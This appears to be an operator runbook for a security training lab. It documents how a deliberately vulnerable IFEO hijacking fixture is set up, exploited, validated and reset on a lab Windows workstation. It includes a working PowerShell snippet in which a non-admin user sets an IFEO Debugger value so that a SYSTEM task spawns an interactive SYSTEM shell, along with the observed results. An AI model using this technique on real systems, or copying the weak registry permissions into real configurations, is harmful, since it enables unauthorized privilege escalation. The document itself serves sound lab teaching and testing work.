# NORTH Topic 19 — IFEO candidate / operator acceptance gate

**Status:** interactive SYSTEM CMD and one complete reset/clean/reapply/validate cycle
**validated on NORTH WS01 on 2026-12-05**. All 19 existing fixtures and the
NORTH AD/WS01 security baselines also passed a unified post-cycle audit.
Keep Candidate and draft PR until promotion and fresh-install impact are reviewed.

**Scope:** NORTH WS01, NORTH\rickon.stark, one dedicated IFEO key for
KingdomIfeoTarget.exe, one registered SYSTEM task named KingdomIfeoHeartbeat,
and one protected fixture directory at C:\Kingdom LPE\IFEO Hijacking.
No UAC/Defender/Firewall changes. No edits to other 19 technique fixtures,
shared KingdomShell.exe, native Windows executable names or global IFEO policy.

## Operator checkout and source checks (Kali)

Use an independent checkout; do not overwrite a working NORTH infrastructure branch:

~~~
git clone --branch feature/north-topic19-ifeo-pilot-20261205 --single-branch \
  https://github.com/daviosardinha/Kingdoms.git \
  "$HOME/kingdoms-topic19-ifeo-pilot"
cd "$HOME/kingdoms-topic19-ifeo-pilot"
bash scripts/check-north-topic19-ifeo.sh --check
~~~

Expected source gate: Python regression tests pass, both Ansible playbooks
pass syntax check, and NORTH_TOPIC19_IFEO_SOURCE_GATE=PASS appears. These
checks do not contact WS01, prove a Registry ACL or prove SYSTEM execution.

## Read-only WS01 residue audit

~~~
bash scripts/check-north-topic19-ifeo.sh --audit
~~~

Expected NORTH_TOPIC19_PREFLIGHT=PASS. The audit refuses lingering
KingdomRestoreTask, NORTH_T19_BatchTokenProbe, NORTH_T19_BatchDiagnostic,
the old SeRestorePrivilege fixture/root and restored-account-right assignment,
or a preexisting new IFEO fixture. It does not remove any of them.
If it fails, stop and inspect the named residue before a scoped cleanup.

## Apply (changes the single candidate on NORTH WS01)

~~~
bash scripts/check-north-topic19-ifeo.sh --apply
bash scripts/check-north-topic19-ifeo.sh --validate
~~~

Expected WINDOWS_LPE_IFEO_HIJACKING=APPLIED and
WINDOWS_LPE_IFEO_HIJACKING=VULNERABLE with unreachable=0, failed=0.
The fixture registers a SYSTEM task that launches a protected dedicated
executable every minute. Initially the dedicated IFEO Debugger value is
*absent*. A candidate vulnerability is not yet a proven exploit.

## Current candidate: isolated local interactive SYSTEM CMD

**Interactive Windows runtime and first reversible lifecycle QUALIFIED on 2026-12-05.** The previous
file-based proof established that Rickon's genuine non-admin,
Medium-integrity RDP token can modify the dedicated 64-bit IFEO Debugger
value and cause a SYSTEM launch. The fixed `whoami /all` file was **not**
an interactive shell and is now superseded as the intended learner outcome.

The current candidate uses the same NORTH `CreateProcessAsUser`/RDP-session
console-launch pattern as previously validated topics 14/15/18, compiled
as the dedicated `KingdomIfeoProof.exe`. The source has no network
listener, reverse TCP connection, or command relay. It accepts only the
dedicated IFEO target, checks local machine WS01 and SYSTEM token, locates
Rickon's active NORTH RDP session, avoids duplicate named CMD windows,
and requests a new SYSTEM CMD in `winsta0\\default` with title
`NORTH_TOPIC19_IFEO_SYSTEM_CMD`.

A SYSTEM scheduled task normally executes in Session 0. The bounded
launcher explicitly selects Rickon's RDP session; simply running
`cmd.exe` under the task without this step would not show the window
on the learner's desktop. Windows reference:
https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessasuserw

The old `--exercise` runner remains **blocked** because Ansible `runas`
was observed to produce High integrity for Rickon. Do not waive that
gate or interpret source CI as proof of the new interactive Windows
behavior.

## Operator pilot: manual learner interaction and independent validation

Use the existing Kali feature checkout. Because the previous version is
already installed, first finish preserving the historical screenshots
and results, and retire only the owned Topic 19 fixture:

~~~bash
cd "$HOME/kingdoms-topic19-ifeo-pilot"
git pull --ff-only origin feature/north-topic19-ifeo-pilot-20261205
bash scripts/check-north-topic19-ifeo.sh --reset &&
bash scripts/check-north-topic19-ifeo.sh --clean &&
bash scripts/check-north-topic19-ifeo.sh --apply &&
bash scripts/check-north-topic19-ifeo.sh --validate
~~~

`--apply` compiles the dedicated launcher from the reviewed source on
WS01 and creates the one owned SYSTEM heartbeat task, IFEO registry key
and protected fixture. It does not modify the shared KingdomShell
source or executable or other Topic fixtures.

**From Rickon's existing non-elevated RDP PowerShell**, confirm
`whoami /user` and Medium integrity `S-1-16-8192`.
Use the native .NET Registry64 API for the sole dedicated value because
`Get-Acl Registry::...` was observed to report PathNotFound on this
WS01 image despite the native key existing. Use a read-only Registry64
handle to enumerate values and a separate SetValue-only handle to write;
otherwise GetValueNames can throw UnauthorizedAccessException.

~~~powershell
$ErrorActionPreference = 'Stop'
if ([Security.Principal.WindowsIdentity]::GetCurrent().Name -ine 'NORTH\rickon.stark' -or
    -not ((& whoami.exe /groups) -match 'S-1-16-8192')) {
    throw 'Require Rickon real Medium-integrity RDP session'
}
$p = 'SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\KingdomIfeoTarget.exe'
$proof = 'C:\Kingdom LPE\IFEO Hijacking\KingdomIfeoProof.exe'
if (-not (Test-Path -LiteralPath $proof -PathType Leaf)) { throw 'Launcher missing' }
$h = [Microsoft.Win32.RegistryKey]::OpenBaseKey('LocalMachine','Registry64')
try {
    # ReadKey and SetValue are distinct access rights; do not enumerate a
    # value list through a handle opened with RegistryRights.SetValue alone.
    $read = $h.OpenSubKey($p, $false)
    if (-not $read) { throw 'IFEO key missing or not readable' }
    try {
        if ($read.GetValueNames() -contains 'Debugger') { throw 'Debugger already configured' }
    } finally { $read.Dispose() }

    $write = $h.OpenSubKey(
        $p,
        [Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,
        [System.Security.AccessControl.RegistryRights]::SetValue)
    if (-not $write) { throw 'Scoped IFEO SetValue unavailable' }
    try {
        $write.SetValue('Debugger', ('"' + $proof + '"'), [Microsoft.Win32.RegistryValueKind]::String)
    } finally { $write.Dispose() }
} finally { $h.Dispose() }
'NORTH_TOPIC19_RICKON_IFEO_WRITE=PASS'
~~~

The next scheduled launch should display a **new CMD window** in
Rickon's RDP desktop with title `NORTH_TOPIC19_IFEO_SYSTEM_CMD`.
In that new window, interactively type `whoami`, `whoami /priv`,
`hostname`, and `echo NORTH_TOPIC19_INTERACTIVE_PASS`; capture
the output and confirm that it remains an open, usable shell.

With this CMD **still open**, run independently on Kali:

~~~bash
bash scripts/check-north-topic19-ifeo.sh --verify-exploit
~~~

The expected marker is
`NORTH_TOPIC19_IFEO_SYSTEM_CMD_PROCESS=PASS|pid=...|session=...`.
This validates a named CMD process owned by SID `S-1-5-18` in a
nonzero interactive session, but **does not alone prove bidirectional
interaction**. Rickon's typed-command screenshot is required as well.

After collecting both forms of evidence, type `exit` **inside the
new SYSTEM CMD** (do not close Rickon's regular RDP PowerShell).
Then run the isolated lifecycle:

~~~bash
bash scripts/check-north-topic19-ifeo.sh --reset &&
bash scripts/check-north-topic19-ifeo.sh --clean &&
bash scripts/check-north-topic19-ifeo.sh --apply &&
bash scripts/check-north-topic19-ifeo.sh --validate
~~~

Reset deliberately fails if a matching SYSTEM CMD is still open; it
does not terminate arbitrary processes or delete unrelated artifacts.
The final reapply leaves Topic 19 ready for a second learner run.

## Live NORTH WS01 qualification checkpoint — 2026-12-05

The operator screenshot shows a **new CMD window** titled
`Administrator: NORTH_TOPIC19_IFEO_SYSTEM_CMD` in Rickon's RDP desktop.
The student typed `whoami && whoami /priv && hostname &&
echo NORTH_TOPIC19_INTERACTIVE_PASS` into that new window and observed
`nt authority\\system`, a SYSTEM privilege listing, `ws01`, the echo marker,
and a returning interactive `C:\\Windows\\system32>` prompt.

Independent Kali verification on the same live window reported
`NORTH_TOPIC19_IFEO_SYSTEM_CMD_PROCESS=PASS|pid=8556|session=8`
and `WINDOWS_LPE_IFEO_HIJACKING=VULNERABLE`, with no failed or unreachable
hosts. After the operator closed the CMD, the isolated Kali sequence
`--reset && --clean && --apply && --validate` succeeded in full:

- Reset: `WINDOWS_LPE_IFEO_HIJACKING=CLEAN`; `changed=1`,
  `failed=0`, `unreachable=0`
- Clean: `WINDOWS_LPE_IFEO_HIJACKING=CLEAN`; `changed=0`,
  `failed=0`, `unreachable=0`
- Reapply: `WINDOWS_LPE_IFEO_HIJACKING=VULNERABLE`; `changed=1`,
  `failed=0`, `unreachable=0`
- Final validate: `WINDOWS_LPE_IFEO_HIJACKING=VULNERABLE`;
  `changed=0`, `failed=0`, `unreachable=0`

Each stage also passed 15/15 focused source tests and Ansible syntax checks.
The final reapplication leaves Topic 19 ready for a second learner run.
These data confirm the **single-topic lifecycle**, not global non-interference:
the other techniques were skipped by the exact Topic 19 selection.

## One-shot post-cycle acceptance (preferred final gate)

The dedicated `scripts/check-north-topic19-postcycle.sh` combines all remaining
checks in a single fail-fast execution from the isolated Topic 19 Kali checkout.
It uses the *current* role manifest (19 Implemented plus one separate IFEO
Candidate); do **not** substitute the old Phase 04 runner, which still references
the retired `sebackup_privilege` technique.

~~~bash
cd "$HOME/kingdoms-topic19-ifeo-pilot" &&
git pull --ff-only origin feature/north-topic19-ifeo-pilot-20261205 &&
bash scripts/check-north-topic19-postcycle.sh --confirm-transient-right
~~~

The explicit `--confirm-transient-right` acknowledges that the existing
`stored_runas_credentials` validation temporarily adds `SeBatchLogonRight`
and restores the original state in its Ansible `always` block. Apart from
this built-in, reversible verification exception, the runner invokes only
validation actions: it never resets/reapplies any scenario, changes VM mode,
or runs an IFEO attack.

Gates run in this order: source/syntax; exact full-lpe vulnerable-state check
for **all 19** implemented techniques; exact IFEO vulnerable-state check;
WS01 secure-channel/Rickon non-admin/UAC/Defender/Firewall; and
WINTERFELL/CASTELBLACK/WS01 AD/DNS/time/trust health. Missing any required
marker or a non-clean play recap fails the entire command.

Expected end markers:

~~~text
NORTH_TOPIC19_IMPLEMENTED_FIXTURES=19/19
NORTH_TOPIC19_IFEO_CANDIDATE=VULNERABLE
NORTH_TOPIC19_POSTCYCLE_SCOPE=VALIDATE_ONLY
NORTH_TOPIC19_POSTCYCLE_ACCEPTANCE=PASS
~~~

Private logs, stage outcomes and `summary.txt` are saved under
`~/Kingdoms-evidence/north-t19-postcycle-*/`. An overall PASS is a source
and configuration non-interference check, **not an additional independent
interactive SYSTEM demonstration**. Any failure must be investigated using
the saved stage log before retrying or promoting.

## Actual unified post-cycle result — 2026-12-05

The operator executed the consolidated acceptance command from the exact Topic 19
feature checkout on commit `e22fb82b76dc469ff90bd47bd3c7d18e217df4c9`.
Every stage reported PASS, with final markers:

~~~text
[PASS] source
[PASS] implemented-19
[PASS] ifeo-candidate
[PASS] ws01-security
[PASS] ad-health
NORTH_TOPIC19_IMPLEMENTED_FIXTURES=19/19
NORTH_TOPIC19_IFEO_CANDIDATE=VULNERABLE
NORTH_TOPIC19_POSTCYCLE_SCOPE=VALIDATE_ONLY
NORTH_TOPIC19_POSTCYCLE_ACCEPTANCE=PASS
~~~

Operator-side evidence:
`/home/stark/Kingdoms-evidence/north-t19-postcycle-qG8ESPiO`.

This was **vulnerable-state configuration validation** for the 19 existing
techniques, not a second exploit of those techniques. The candidate's
interactive SYSTEM CMD and reversible lifecycle were proved earlier in
this same qualification sequence. The existing stored RunAs validation
temporarily grants/restores `SeBatchLogonRight`.

**Promotion decision:** Keep `ifeo_hijacking` as a Candidate pending
a controlled code review of the new default installation profile and a
fresh-install integration test. Promoting it would make all future
`full-lpe` installations seed the IFEO fixture automatically; passing
this already-provisioned WS01 runtime does not by itself prove a clean
install succeeds. An optional second interactive exploit after reapply
can further establish repeatability without changing the present result.

## Acceptance holds

- [x] Rickon's genuine non-admin Medium-integrity RDP token and exact IFEO SetValue observed.
- [x] Dedicated IFEO launcher compiled and applied on real NORTH WS01.
- [x] New local SYSTEM CMD observed in Rickon's RDP desktop.
- [x] Independent SYSTEM owner SID, PID 8556 and session ID 8 observed.
- [x] Multiple commands typed directly inside SYSTEM CMD; identity, privileges, hostname, echo and returning prompt captured.
- [x] Interactive CMD closed; scoped reset, clean validation, reapply and final vulnerable validation passed.
- [ ] Repeat interactive exploit from the newly re-applied clean-start fixture if required for repeatability.
- [x] All 19 existing implemented scenario vulnerable-state checks passed after the Topic 19 lifecycle.
- [x] NORTH secure channel, AD/DNS/time/trust, Rickon RDP, UAC, Defender and Firewall passed after the lifecycle.
- [ ] Only after remaining checks: update the Notion learner lesson, promote from Candidate and review PR for merging.

## Historical bounded proof (superseded)

The 2026-12-05 fixed file proof was successful and remains recorded in this PR. Its `KingdomIfeoProof.txt` artifact is not created by the current interactive candidate. Do not reuse the previous file-based validation as evidence that an interactive CMD exists.

